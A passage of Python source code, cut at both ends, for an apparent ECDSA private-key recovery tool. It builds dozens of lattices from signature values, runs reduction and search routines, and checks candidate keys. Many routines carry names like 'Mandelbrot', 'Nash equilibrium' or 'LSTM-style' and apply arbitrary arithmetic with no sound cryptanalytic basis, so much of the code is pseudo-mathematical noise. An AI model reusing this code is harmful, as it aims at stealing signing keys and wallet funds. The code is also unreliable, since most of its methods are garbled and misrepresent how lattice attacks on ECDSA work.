        for i in range(1, min(n + 1, dim)):
            key_signature = signatures[(i - 1) % n]
            delta_z = (query_signature.z - key_signature.z) % N_val
            delta_r = (query_signature.r - key_signature.r) % N_val
            attention_score = int(1000.0 / (1.0 + abs(delta_z) + abs(delta_r)))
            M[i, 0] = int(delta_r * scale * attention_score / 1000)
            M[i, i] = int(bound)
            if i < dim - 1:
                M[i, i + 1] = int(delta_z * scale * attention_score / 1000)
        return M

    @staticmethod
    def build_convolution_multi_signature_lattice(signatures, mask, known_val, N_val, kernel_size=3):
        n = len(signatures)
        dim = min(n + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        for i in range(1, min(n + 1, dim)):
            conv_sum_r = 0
            conv_sum_z = 0
            for k in range(kernel_size):
                idx = (i - 1 + k) % n
                s = signatures[idx]
                conv_sum_r = (conv_sum_r + s.r) % N_val
                conv_sum_z = (conv_sum_z + s.z) % N_val
            M[i, 0] = int(conv_sum_r * scale)
            M[i, i] = int(bound)
            if i + 1 < dim:
                M[i, i + 1] = int(conv_sum_z * scale)
        return M

    @staticmethod
    def build_transformer_multi_signature_lattice(signatures, mask, known_val, N_val, heads=4):
        n = len(signatures)
        dim = min(n * heads + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        for h in range(heads):
            offset = h * n + 1
            for i in range(n):
                row = offset + i
                if row >= dim:
                    break
                s1 = signatures[i]
                s2 = signatures[(i + h + 1) % n]
                delta_z = (s1.z - s2.z) % N_val
                delta_r = (s1.r - s2.r) % N_val
                M[row, 0] = int(delta_r * scale)
                M[row, row] = int(bound)
                col = ((h + 1) * n // heads + i) % (dim - 1) + 1
                if col < dim and col != row:
                    M[row, col] = int(delta_z * scale)
        return M

    @staticmethod
    def build_residual_multi_signature_lattice(signatures, mask, known_val, N_val):
        n = len(signatures)
        dim = min(n + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        identity_skip = min(5, dim)
        for i in range(1, min(n + 1, dim)):
            s1 = signatures[(i - 1) % n]
            s2 = signatures[i % n]
            delta_z = (s1.z - s2.z) % N_val
            delta_r = (s1.r - s2.r) % N_val
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            skip_idx = (i + identity_skip) % dim
            if skip_idx > 0 and skip_idx < dim and skip_idx != i:
                M[i, skip_idx] = int(delta_z * scale)
        return M

    @staticmethod
    def build_dense_multi_signature_lattice(signatures, mask, known_val, N_val):
        n = len(signatures)
        dim = min(n * 2 + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        for i in range(1, min(n + 1, dim)):
            s = signatures[(i - 1) % n]
            M[i, 0] = int(s.r * scale)
            M[i, i] = int(bound)
            M[i, min(n + i, dim - 1)] = int(s.z * scale)
        for i in range(n + 1, dim):
            M[i, 0] = int(scale)
            M[i, i] = int(bound)
        return M

    @staticmethod
    def build_lstm_style_lattice(signatures, mask, known_val, N_val):
        n = len(signatures)
        dim = min(n * 4 + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        forget_gate = 0.5
        input_gate = 0.5
        output_gate = 0.5
        for i in range(1, min(n + 1, dim)):
            s = signatures[(i - 1) % n]
            gate_val = int(1000 * (forget_gate + input_gate + output_gate) / 3)
            M[i, 0] = int(s.r * scale * gate_val / 1000)
            M[i, i] = int(bound)
            if i + n < dim:
                M[i, i + n] = int(s.z * scale * gate_val / 1000)
        return M

    @staticmethod
    def build_gru_style_lattice(signatures, mask, known_val, N_val):
        n = len(signatures)
        dim = min(n * 3 + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N_val * scale)
        update_gate = 0.5
        reset_gate = 0.5
        for i in range(1, min(n + 1, dim)):
            s = signatures[(i - 1) % n]
            gate_val = int(1000 * (update_gate + reset_gate) / 2)
            M[i, 0] = int(s.r * scale * gate_val / 1000)
            M[i, i] = int(bound)
            if i + n < dim:
                M[i, i + n] = int(s.z * scale)
        return M

class UniversalLatticeBuilder:
    ALL_CONSTRUCTORS = [
        AdvancedLatticeConstructor.build_ntru_ecdsa_lattice,
        AdvancedLatticeConstructor.build_circulant_ecdsa_lattice,
        AdvancedLatticeConstructor.build_toeplitz_ecdsa_lattice,
        AdvancedLatticeConstructor.build_hankel_ecdsa_lattice,
        AdvancedLatticeConstructor.build_vandermonde_ecdsa_lattice,
        AdvancedLatticeConstructor.build_cauchy_ecdsa_lattice,
        AdvancedLatticeConstructor.build_hadamard_ecdsa_lattice,
        AdvancedLatticeConstructor.build_banded_ecdsa_lattice,
        AdvancedLatticeConstructor.build_sparse_ecdsa_lattice,
        AdvancedLatticeConstructor.build_block_diagonal_ecdsa_lattice,
        AdvancedLatticeConstructor.build_kronecker_ecdsa_lattice,
        AdditionalLatticeConstructors.build_dwt_ecdsa_lattice,
        AdditionalLatticeConstructors.build_wavelet_ecdsa_lattice,
        AdditionalLatticeConstructors.build_permutation_ecdsa_lattice,
        AdditionalLatticeConstructors.build_randomized_ecdsa_lattice,
        AdditionalLatticeConstructors.build_fractal_ecdsa_lattice,
        GraphBasedLatticeEngine.build_path_graph_lattice,
        GraphBasedLatticeEngine.build_cycle_graph_lattice,
        GraphBasedLatticeEngine.build_wheel_graph_lattice,
        GraphBasedLatticeEngine.build_grid_graph_lattice,
        GraphBasedLatticeEngine.build_hypercube_lattice,
        GraphBasedLatticeEngine.build_random_graph_lattice,
        GraphBasedLatticeEngine.build_scale_free_lattice,
        GraphBasedLatticeEngine.build_small_world_lattice,
        GraphBasedLatticeEngine.build_complete_bipartite_lattice,
        GraphBasedLatticeEngine.build_tree_lattice,
        FractalLatticeConstructors.build_sierpinski_lattice,
        FractalLatticeConstructors.build_cantor_lattice,
        FractalLatticeConstructors.build_mandelbrot_lattice,
        FractalLatticeConstructors.build_koch_lattice,
        FractalLatticeConstructors.build_dragon_curve_lattice,
        IteratedFunctionSystemLattice.build_ifs_lattice,
        IteratedFunctionSystemLattice.build_barnsley_fern_lattice,
        ChaosTheoryLatticeConstructors.build_logistic_map_lattice,
        ChaosTheoryLatticeConstructors.build_henon_map_lattice,
        ChaosTheoryLatticeConstructors.build_lorenz_lattice,
        ChaosTheoryLatticeConstructors.build_rossler_lattice,
        QuantumInspiredLatticeEngine.build_quantum_walk_lattice,
        QuantumInspiredLatticeEngine.build_quantum_fourier_lattice,
        QuantumInspiredLatticeEngine.build_quantum_entanglement_lattice,
        QuantumInspiredLatticeEngine.build_quantum_annealing_lattice,
        InformationGeometryEngine.fisher_information_lattice,
        InformationGeometryEngine.natural_gradient_lattice,
        DynamicalSystemsLattice.build_arnold_cat_map_lattice,
        DynamicalSystemsLattice.build_tent_map_lattice,
        DynamicalSystemsLattice.build_circle_map_lattice,
        DynamicalSystemsLattice.build_chebyshev_map_lattice,
        StatisticalMechanicsLattice.build_ising_lattice,
        StatisticalMechanicsLattice.build_potts_model_lattice,
        StatisticalMechanicsLattice.build_xy_model_lattice,
        StatisticalMechanicsLattice.build_percolation_lattice,
        NumberFieldLatticeEngine.build_quadratic_field_lattice,
        NumberFieldLatticeEngine.build_cyclotomic_field_lattice,
        NumberFieldLatticeEngine.build_real_embedding_lattice,
        NumberFieldLatticeEngine.build_complex_multiplication_lattice,
    ]

    @staticmethod
    def build_all_lattices(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        lattices = []
        for constructor in UniversalLatticeBuilder.ALL_CONSTRUCTORS:
            try:
                M = constructor(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound)
                lattices.append(M)
            except Exception:
                continue
        return lattices

    @staticmethod
    def build_all_multi_signature_lattices(signatures, mask, known_val, N_val):
        lattices = []
        builders = [
            MultiSignatureLatticeBuilder.build_pairwise_lattice,
            MultiSignatureLatticeBuilder.build_chain_lattice,
            MultiSignatureLatticeBuilder.build_cycle_lattice,
            MultiSignatureLatticeBuilder.build_star_lattice,
            MultiSignatureLatticeBuilder.build_complete_graph_lattice,
            AdvancedMultiSignatureLatticeEngine.build_weighted_multi_signature_lattice,
            AdvancedMultiSignatureLatticeEngine.build_layered_multi_signature_lattice,
            AdvancedMultiSignatureLatticeEngine.build_attention_multi_signature_lattice,
            AdvancedMultiSignatureLatticeEngine.build_convolution_multi_signature_lattice,
            AdvancedMultiSignatureLatticeEngine.build_transformer_multi_signature_lattice,
            AdvancedMultiSignatureLatticeEngine.build_residual_multi_signature_lattice,
            AdvancedMultiSignatureLatticeEngine.build_dense_multi_signature_lattice,
            AdvancedMultiSignatureLatticeEngine.build_lstm_style_lattice,
            AdvancedMultiSignatureLatticeEngine.build_gru_style_lattice,
        ]
        for builder in builders:
            try:
                M = builder(signatures, mask, known_val, N_val)
                lattices.append(M)
            except Exception:
                continue
        return lattices

class ComprehensiveLatticeSolver:
    @staticmethod
    def solve_with_all_lattices(solver, cluster, mask, known_val, dims=None):
        if dims is None:
            dims = [30, 40, 50, 60, 80, 100, 124]
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        constructors = UniversalLatticeBuilder.ALL_CONSTRUCTORS[:30]
        for dim in dims:
            for constructor in constructors:
                try:
                    M = constructor(s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound)
                    M = LatticePreconditioner.full_precondition(M, dim, bound)
                    M = AdaptiveLatticeReductionEngine.progressive_multistage_reduction(M, dim)
                    for i in range(min(dim, 30)):
                        for j in range(min(dim, 15)):
                            d_cand = abs(int(M[i, j])) % N
                            if 0 < d_cand < N:
                                if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                    return d_cand
                except Exception:
                    continue
        return None

    @staticmethod
    def solve_with_all_reductions(solver, cluster, mask, known_val, dim=80):
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        M = AdvancedLatticeConstructor.build_ntru_ecdsa_lattice(
            s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound
        )
        reductions = [
            AdaptiveLatticeReductionEngine.progressive_multistage_reduction,
            AdaptiveLatticeReductionEngine.iterative_deep_refinement,
            AdaptiveLatticeReductionEngine.randomized_restart_reduction,
            AdaptiveLatticeReductionEngine.adaptive_block_growth,
            AdvancedLatticeBasisTransformations.seysen_reduction,
            AdvancedLatticeBasisTransformations.korkine_zolotareff_reduction,
            AdvancedLatticeBasisTransformations.minkowski_reduction,
            AdvancedLatticeBasisTransformations.gauss_reduction_2d,
            AdvancedLatticeBasisTransformations.sdbkz_reduction,
            BlockReductionVariants.recursive_bkz,
            BlockReductionVariants.local_block_reduction,
            BlockReductionVariants.extreme_pruning_reduction,
            BlockReductionVariants.progressive_deepening,
        ]
        for reduction in reductions:
            try:
                M_copy = IntegerMatrix(dim, dim)
                for i in range(dim):
                    for j in range(dim):
                        M_copy[i, j] = int(M[i, j])
                reduction(M_copy, dim)
                for i in range(min(dim, 40)):
                    for j in range(min(dim, 20)):
                        d_cand = abs(int(M_copy[i, j])) % N
                        if 0 < d_cand < N:
                            if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
            except Exception:
                continue
        return None

    @staticmethod
    def solve_with_all_preconditioners(solver, cluster, mask, known_val, dim=60):
        s1, s2 = cluster
        unknown_bits = 256 - bin(mask).count('1')
        bound = 2 ** min(unknown_bits, 128)
        M = AdvancedLatticeConstructor.build_ntru_ecdsa_lattice(
            s1.s, s2.s, s1.z, s2.z, s1.r, s2.r, N, mask, known_val, dim, bound
        )
        preconditioners = [
            AdvancedLatticePreconditioner.weighted_orthogonalization,
            AdvancedLatticePreconditioner.randomized_size_reduction,
            AdvancedLatticePreconditioner.greedy_size_reduction,
            AdvancedLatticePreconditioner.lazy_size_reduction,
            AdvancedLatticePreconditioner.basis_refinement,
            SpectralLatticePreconditioner.spectral_filtering,
            SpectralLatticePreconditioner.eigenvalue_scaling,
            SpectralLatticePreconditioner.low_rank_perturbation,
            SpectralLatticePreconditioner.tikhonov_preconditioning,
            StatisticalLatticePreconditioner.normalize_rows,
            StatisticalLatticePreconditioner.standardize_columns,
            StatisticalLatticePreconditioner.robust_scaling,
            StatisticalLatticePreconditioner.winsorize_basis,
            GeometricLatticePreconditioner.spherical_embedding,
            GeometricLatticePreconditioner.projective_embedding,
            GeometricLatticePreconditioner.hyperbolic_embedding,
            GeometricLatticePreconditioner.conformal_mapping,
        ]
        for preconditioner in preconditioners:
            try:
                M_copy = IntegerMatrix(dim, dim)
                for i in range(dim):
                    for j in range(dim):
                        M_copy[i, j] = int(M[i, j])
                preconditioner(M_copy, dim)
                LLL.reduction(M_copy)
                for i in range(min(dim, 30)):
                    for j in range(min(dim, 15)):
                        d_cand = abs(int(M_copy[i, j])) % N
                        if 0 < d_cand < N:
                            if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                                return d_cand
            except Exception:
                continue
        return None

class UniversalSearchEngine:
    ALL_SEARCHES = [
        AdvancedNeighborSearchEngine.exponential_search,
        AdvancedNeighborSearchEngine.fibonacci_search,
        AdvancedNeighborSearchEngine.pattern_search,
        ExtendedSearchEngineV2.simulated_annealing_search,
        ExtendedSearchEngineV2.genetic_algorithm_search,
        ExtendedSearchEngineV2.particle_swarm_search,
        ExtendedSearchEngineV2.hill_climbing_search,
        ExtendedSearchEngineV2.tabu_search,
        AdvancedHillClimbingEngine.stochastic_hill_climbing,
        AdvancedHillClimbingEngine.random_restart_hill_climbing,
        AdvancedHillClimbingEngine.iterative_deepening_hill_climbing,
        SwarmIntelligenceEngine.ant_colony_search,
        SwarmIntelligenceEngine.artificial_bee_colony,
        SwarmIntelligenceEngine.firefly_algorithm,
        MultiScaleSearchEngine.coarse_to_fine_search,
        MultiScaleSearchEngine.pyramid_search,
        MultiScaleSearchEngine.octree_style_search,
        MultiScaleSearchEngine.wavelet_multiresolution_search,
        ProbabilisticSearchEngine.random_walk_with_restart,
        ProbabilisticSearchEngine.metropolis_hastings_search,
        ProbabilisticSearchEngine.gibbs_sampling_search,
        ProbabilisticSearchEngine.importance_sampling_search,
        CombinatorialSearchEngine.meet_in_the_middle,
        CombinatorialSearchEngine.birthday_paradox_search,
        CombinatorialSearchEngine.walsh_hadamard_search,
        TopologyBasedSearchEngine.bfs_search,
        TopologyBasedSearchEngine.dfs_search,
        TopologyBasedSearchEngine.bidirectional_search,
        TopologyBasedSearchEngine.a_star_search,
    ]

    @staticmethod
    def search_all(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        for search_func in UniversalSearchEngine.ALL_SEARCHES:
            try:
                result = search_func(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster)
                if result and verifier.check_key(result, sig=cluster[0], full_k=None):
                    return result
            except Exception:
                continue
        return None

class UniversalMathEngine:
    ALL_APPROACHES = [
        AdvancedKummerApproach.kummer_extension_search,
        AdvancedKummerApproach.cyclotomic_field_search,
        AdvancedKummerApproach.hilbert_class_field_approach,
        AdvancedGaloisTheory.galois_orbit_search,
        AdvancedGaloisTheory.fixed_field_approach,
        ArithmeticGeometryEngine.elliptic_curve_analogy,
        ArithmeticGeometryEngine.tate_module_approach,
        ArithmeticGeometryEngine.weil_pairing_analogy,
        ArithmeticGeometryEngine.hasse_principle_search,
        ArithmeticGeometryEngine.poincare_series_search,
        ArithmeticGeometryEngine.zeta_function_approach,
        NumberTheoreticTransformEngine.convolution_ecdsa,
        CRTSolverEngine.crt_solve_ecdsa,
        CRTSolverEngine.crt_with_lattice,
        PolynomialSystemSolver.groebner_style_ecdsa,
        PolynomialSystemSolver.resultant_style_ecdsa,
        SubfieldAnalysisEngine.subfield_decomposition_ecdsa,
        DifferentialAnalysisEngine.differential_cryptanalysis_ecdsa,
        DifferentialAnalysisEngine.integral_cryptanalysis_ecdsa,
        DifferentialAnalysisEngine.higher_order_differential,
        IntegralApproachEngine.riemann_sum_approach,
        IntegralApproachEngine.monte_carlo_integral,
        IntegralApproachEngine.trapezoidal_rule_approach,
        IntegralApproachEngine.simpson_rule_approach,
        GeneratingFunctionEngine.generating_function_approach,
        GeneratingFunctionEngine.exponential_generating_function,
        GeneratingFunctionEngine.partition_function_approach,
        CodingTheoryEngine.reed_solomon_hint,
        CodingTheoryEngine.bch_code_hint,
        CodingTheoryEngine.convolutional_code_hint,
        GameTheoryEngine.minimax_strategy,
        GameTheoryEngine.nash_equilibrium_search,
        GameTheoryEngine.correlated_equilibrium_search,
        AdvancedProbabilisticModeling.hidden_markov_model_approach,
        AdvancedProbabilisticModeling.belief_propagation_approach,
        AdvancedProbabilisticModeling.variational_inference_approach,
        AdvancedProbabilisticModeling.expectation_propagation,
    ]

    @staticmethod
    def apply_all(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        all_candidates = set()
        for approach in UniversalMathEngine.ALL_APPROACHES:
            try:
                if approach in [GameTheoryEngine.minimax_strategy, GameTheoryEngine.nash_equilibrium_search, GameTheoryEngine.correlated_equilibrium_search,
                                AdvancedProbabilisticModeling.hidden_markov_model_approach, AdvancedProbabilisticModeling.belief_propagation_approach,
                                AdvancedProbabilisticModeling.variational_inference_approach, AdvancedProbabilisticModeling.expectation_propagation]:
                    result = approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster)
                else:
                    result = approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val)
                if isinstance(result, list):
                    for d in result:
                        if isinstance(d, int) and 0 < d < N_val:
                            all_candidates.add(d)
                elif isinstance(result, int) and 0 < result < N_val:
                    all_candidates.add(result)
            except Exception:
                continue
        return sorted(all_candidates)

class AdvancedInterpolationEngine:
    @staticmethod
    def lagrange_interpolation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        points = [(i, (d_approx * i) % N_val) for i in range(1, 10)]
        def interpolate(x):
            result = 0
            for i, (xi, yi) in enumerate(points):
                Li = 1
                for j, (xj, _) in enumerate(points):
                    if i != j:
                        Li = (Li * (x - xj) * pow(xi - xj, -1, N_val)) % N_val
                result = (result + yi * Li) % N_val
            return result
        candidates = [interpolate(0)]
        for x in range(1, 50):
            candidates.append(interpolate(x))
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def newton_interpolation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        x_vals = list(range(1, 8))
        y_vals = [(d_approx * x) % N_val for x in x_vals]
        n = len(x_vals)
        divided_diff = [[0]*n for _ in range(n)]
        for i in range(n):
            divided_diff[i][0] = y_vals[i]
        for j in range(1, n):
            for i in range(n - j):
                divided_diff[i][j] = ((divided_diff[i+1][j-1] - divided_diff[i][j-1]) * pow(x_vals[i+j] - x_vals[i], -1, N_val)) % N_val
        def evaluate(x):
            result = divided_diff[0][0]
            product = 1
            for i in range(1, n):
                product = (product * (x - x_vals[i-1])) % N_val
                result = (result + divided_diff[0][i] * product) % N_val
            return result
        candidates = [evaluate(0)]
        for x in range(-20, 21):
            candidates.append(evaluate(x))
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def spline_interpolation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        points = [(i, (d_approx * i) % N_val) for i in range(1, 6)]
        coefficients = []
        for i in range(len(points) - 1):
            x0, y0 = points[i]
            x1, y1 = points[i + 1]
            slope = ((y1 - y0) * pow(x1 - x0, -1, N_val)) % N_val
            coefficients.append((y0, slope))
        candidates = [d_approx]
        for i, (intercept, slope) in enumerate(coefficients):
            for x in range(1, 20):
                val = (intercept + slope * x) % N_val
                candidates.append(val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def chebyshev_interpolation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        n = 8
        points = []
        for k in range(1, n + 1):
            x = int(math.cos((2 * k - 1) * math.pi / (2 * n)) * 100)
            y = (d_approx * x) % N_val
            points.append((x, y))
        coefficients = []
        for j in range(n):
            c_j = 0
            for k in range(n):
                x_k, y_k = points[k]
                c_j += y_k * math.cos(j * math.acos(x_k / 100.0))
            c_j *= (2.0 / n)
            if j == 0:
                c_j /= 2
            coefficients.append(int(c_j) % N_val)
        candidates = [sum(coefficients) % N_val, d_approx]
        for i in range(1, 20):
            val = sum(c * int(math.cos(j * math.acos(i / 20.0)) * 1000) for j, c in enumerate(coefficients)) % N_val
            candidates.append(val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def hermite_interpolation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        points = [(0, d_approx, delta_r), (1, (d_approx + delta_r) % N_val, delta_z)]
        def hermite_eval(x):
            result = 0
            for i, (xi, yi, dyi) in enumerate(points):
                Li = 1
                for j, (xj, _, _) in enumerate(points):
                    if i != j:
                        Li = (Li * (x - xj) * pow(xi - xj, -1, N_val)) % N_val
                Li_prime = 0
                for j, (xj, _, _) in enumerate(points):
                    if i != j:
                        Li_prime += pow(xi - xj, -1, N_val)
                Qi = (1 - 2 * Li_prime * (x - xi)) % N_val
                Hi = (Qi * Li * Li) % N_val
                Ki = ((x - xi) * Li * Li) % N_val
                result = (result + yi * Hi + dyi * Ki) % N_val
            return result
        candidates = [hermite_eval(0), hermite_eval(2)]
        for x in range(-10, 11):
            candidates.append(hermite_eval(x))
        return list(set(c for c in candidates if 0 < c < N_val))

class AdvancedExtrapolationEngine:
    @staticmethod
    def richardson_extrapolation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        h_values = [N_val // 100, N_val // 200, N_val // 400, N_val // 800]
        approximations = []
        for h in h_values:
            val = (d_approx + h * delta_r) % N_val
            approximations.append(val)
        n = len(approximations)
        richardson = approximations[0]
        for k in range(1, min(n, 4)):
            factor = 4 ** k
            new_approx = []
            for i in range(n - k):
                extrapolated = ((factor * approximations[i+1] - approximations[i]) * pow(factor - 1, -1, N_val)) % N_val
                new_approx.append(extrapolated)
            if new_approx:
                richardson = new_approx[0]
                approximations = new_approx
        return richardson if 0 < richardson < N_val else None

    @staticmethod
    def aitken_extrapolation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        x0 = d_approx
        x1 = (d_approx + delta_r) % N_val
        x2 = (d_approx + 2 * delta_r) % N_val
        denominator = (x2 - 2 * x1 + x0) % N_val
        if denominator == 0:
            return None
        aitken = (x0 - (x1 - x0) ** 2 * pow(denominator, -1, N_val)) % N_val
        return aitken if 0 < aitken < N_val else None

    @staticmethod
    def shanks_transformation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        sequence = [(d_approx + i * delta_r) % N_val for i in range(6)]
        shanks = []
        for n in range(len(sequence) - 2):
            a_n = sequence[n]
            a_n1 = sequence[n+1]
            a_n2 = sequence[n+2]
            denom = (a_n2 - 2 * a_n1 + a_n) % N_val
            if denom != 0:
                e_n = (a_n1 - (a_n2 - a_n1) * (a_n1 - a_n) * pow(denom, -1, N_val)) % N_val
                shanks.append(e_n)
        return shanks[0] if shanks and 0 < shanks[0] < N_val else None

    @staticmethod
    def epsilon_algorithm_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        epsilon = [[(d_approx + i * delta_r) % N_val for i in range(8)]]
        for k in range(1, 5):
            row = []
            for n in range(len(epsilon[k-1]) - 2):
                diff = (epsilon[k-1][n+2] - epsilon[k-1][n+1]) % N_val
                if diff == 0:
                    row.append(epsilon[k-1][n+1])
                else:
                    val = (epsilon[k-1][n+1] + (epsilon[k-1][n+1] - epsilon[k-1][n]) * pow(diff, -1, N_val)) % N_val
                    row.append(val)
            epsilon.append(row)
        for row in reversed(epsilon):
            if row:
                return row[0] if 0 < row[0] < N_val else None
        return None

class NevilleInterpolationEngine:
    @staticmethod
    def neville_interpolation_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        x = [i for i in range(1, 6)]
        Q = [[(d_approx * xi) % N_val for xi in x]]
        for k in range(1, len(x)):
            row = []
            for i in range(len(x) - k):
                numerator = ((x[i] - 0) * Q[k-1][i+1] - (x[i+k] - 0) * Q[k-1][i]) % N_val
                denominator = (x[i] - x[i+k]) % N_val
                if denominator == 0:
                    row.append(Q[k-1][i])
                else:
                    row.append((numerator * pow(denominator, -1, N_val)) % N_val)
            Q.append(row)
        if Q and Q[-1]:
            return Q[-1][0] if 0 < Q[-1][0] < N_val else None
        return None

    @staticmethod
    def divided_differences_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        x = [i for i in range(1, 8)]
        f = [(d_approx * xi) % N_val for xi in x]
        n = len(x)
        table = [[0]*n for _ in range(n)]
        for i in range(n):
            table[i][0] = f[i]
        for j in range(1, n):
            for i in range(n - j):
                denom = (x[i+j] - x[i]) % N_val
                if denom == 0:
                    table[i][j] = table[i][j-1]
                else:
                    table[i][j] = ((table[i+1][j-1] - table[i][j-1]) * pow(denom, -1, N_val)) % N_val
        result = table[0][0]
        product = 1
        for i in range(1, n):
            product = (product * (0 - x[i-1])) % N_val
            result = (result + table[0][i] * product) % N_val
        return result if 0 < result < N_val else None

class RombergIntegrationEngine:
    @staticmethod
    def romberg_integration_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        R = [[0]*5 for _ in range(5)]
        for i in range(5):
            n = 2 ** i
            h = N_val // n
            integral = 0
            for k in range(n + 1):
                x = k * h
                fx = (delta_r * x + delta_z) % N_val
                coeff = 1 if k in [0, n] else (2 if k % 2 == 0 else 4)
                integral += coeff * fx
            integral = (integral * h) // (3 * N_val) if i > 0 else (integral * h) // (2 * N_val)
            R[i][0] = integral
        for j in range(1, 5):
            for i in range(j, 5):
                factor = 4 ** j
                R[i][j] = ((factor * R[i][j-1] - R[i-1][j-1]) * pow(factor - 1, -1, N_val)) % N_val
        return R[4][4] if 0 < R[4][4] < N_val else d_approx

    @staticmethod
    def adaptive_integration_ecdsa(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        def integrate(a, b, eps=1000):
            c = (a + b) // 2
            fa = (delta_r * a + delta_z) % N_val
            fb = (delta_r * b + delta_z) % N_val
            fc = (delta_r * c + delta_z) % N_val
            S = (b - a) * (fa + 4 * fc + fb) // 6
            S_left = (c - a) * (fa + 4 * ((delta_r * ((a+c)//2) + delta_z) % N_val) + fc) // 6
            S_right = (b - c) * (fc + 4 * ((delta_r * ((c+b)//2) + delta_z) % N_val) + fb) // 6
            if abs(S - S_left - S_right) < eps:
                return S_left + S_right
            return integrate(a, c, eps // 2) + integrate(c, b, eps // 2)
        result = (d_approx + integrate(0, N_val // 1000)) % N_val
        return result if 0 < result < N_val else None

class PadicAnalysisEngine:
    @staticmethod
    def padic_expansion_extended(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, primes=[2, 3, 5, 7]):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        all_candidates = set()
        for p in primes:
            expansion = []
